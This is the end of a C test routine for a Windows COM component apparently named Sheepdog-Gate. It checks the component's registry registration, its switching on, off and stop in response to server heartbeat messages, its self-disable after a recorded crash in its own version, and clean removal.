    gk_settle(NULL); gk_read(LIST, KEY_WOW64_64KEY, NULL, v, sizeof v); i = strcmp(v, "sheepdog") == 0;
    gk_read(CLASS "\\InprocServer32", KEY_WOW64_64KEY, NULL, v, sizeof v); i &= strcmp(v, path) == 0;
    gk_read(CLASS "\\InprocServer32", KEY_WOW64_64KEY, "ThreadingModel", v, sizeof v);
    CHECK(i && strcmp(v, "Both") == 0, "with it, its place and the list");
    #define IS_ON() (gk_read(LIST, KEY_WOW64_64KEY, NULL, v, sizeof v), v[0] != 0)
    gk_settle("server"); i = IS_ON(); gk_settle(NULL); i |= IS_ON();
    CHECK(!i, "the server says off: gone, also after a restart");
    gk_settle(""); CHECK(IS_ON(), "...and on again");
    gk_settle(SD_VERSION); i = IS_ON(); gk_settle(""); i |= IS_ON(); gk_settle("server"); gk_settle(""); i |= IS_ON();
    CHECK(!i, "a program fell over in this version: off, whatever the server says");
    gk_write(GK_OWN_KEY, KEY_WOW64_64KEY, GK_OFF, "1.0.0.1"); gk_settle(NULL);
    CHECK(IS_ON(), "...a newer one is used again");
    CHECK(gk_settle(SD_VERSION) == 1 && gk_settle(SD_VERSION) == 0, "a fall is news once");
    i = g_said_n = 0; gk_tell_off();
    CHECK(g_said_n == 1 && !strcmp(g_said[0].r.id, "self_gate_off") && g_said[0].act == SD_ACT_NONE && said(0, "Detail")[0], "...and told of");
    gk_write(GK_OWN_KEY, KEY_WOW64_64KEY, GK_OFF, "");

    /* --- what the server says --- */
    #define STOPS() (gk_read(GK_OWN_KEY, KEY_WOW64_64KEY, GK_STOPS, v, sizeof v), (int)g_gk_stops * 10 + !strcmp(v, "1"))
    #define SAYS(a) gk_heartbeat(a, "", "sd_x")
    gk_heartbeat("{\"gate\":\"on\"}", "", "sd_x");
    g_gk_thread = g_gk_end;
    SAYS("{\"ok\":true,\"gate\":\"on\",\"gate_allow\":\"\"}"); CHECK(STOPS() == 0 && IS_ON(), "on: it counts");
    SAYS("{\"ok\":true,\"gate\":\"stop\",\"gate_allow\":\"7925a6456524e69fb2923cbc1cabb3b0463de3e4e683d7386a3682c314f4677b\"}"); CHECK(STOPS() == 11 && g_gk_list_n == 1 && IS_ON(), "stop: it stops, with the list");
    SAYS("{\"ok\":true}"); SAYS("{\"gate\":\"maybe\"}"); SAYS("<html>"); CHECK(STOPS() == 11 && g_gk_list_n == 1, "what is not named, or no word of ours, changes nothing");
    g_gk_stops = 0; gk_stop_mode(-1); CHECK(STOPS() == 11, "...a restart neither");
    SAYS("{\"gate\":\"off\"}"); CHECK(STOPS() == 0 && !IS_ON(), "off: not used, and not stopping");
    SAYS("{\"gate\":\"stop\"}"); CHECK(STOPS() == 11 && IS_ON(), "...and back");
    gk_heartbeat("{\"gate\":\"stop\",\"gate_allow\":\"7925a6456524e69fb2923cbc1cabb3b0463de3e4e683d7386a3682c314f4677b\"}", "", SD_LOCAL_KEY "x"); CHECK(STOPS() == 0 && g_gk_list_n == 0 && IS_ON(), "used without registering: it only counts, whatever is said");
    g_gk_thread = NULL;
    sd_gate_end(); i = IS_ON(); gk_read(CLASS, KEY_WOW64_64KEY, NULL, v, sizeof v);
    CHECK(!i && !v[0], "the removal leaves nothing");
    RegCloseKey(g_hive); RegDeleteTreeA(HKEY_CURRENT_USER, "Software\\sheepdog-gate-test");
    { wchar_t x[600];
      swprintf(x, 600, L"<EventData><Data>powershell.exe</Data><Data>10.0.1</Data><Data>Sheepdog-Gate-1.dll</Data><Data>%hs</Data></EventData>", SD_VERSION);
      CHECK(gk_is_fall(x), "a fall in this version is known");
      CHECK(!gk_is_fall(L"<Data>powershell.exe</Data><Data>sheepdog-gate-1.dll</Data><Data>1.0.0.1</Data>") && !gk_is_fall(L"<Data>powershell.exe</Data><Data>clr.dll</Data>"), "...another version's, and another part's, is not ours"); }
    return FINISH("gate_test");
}
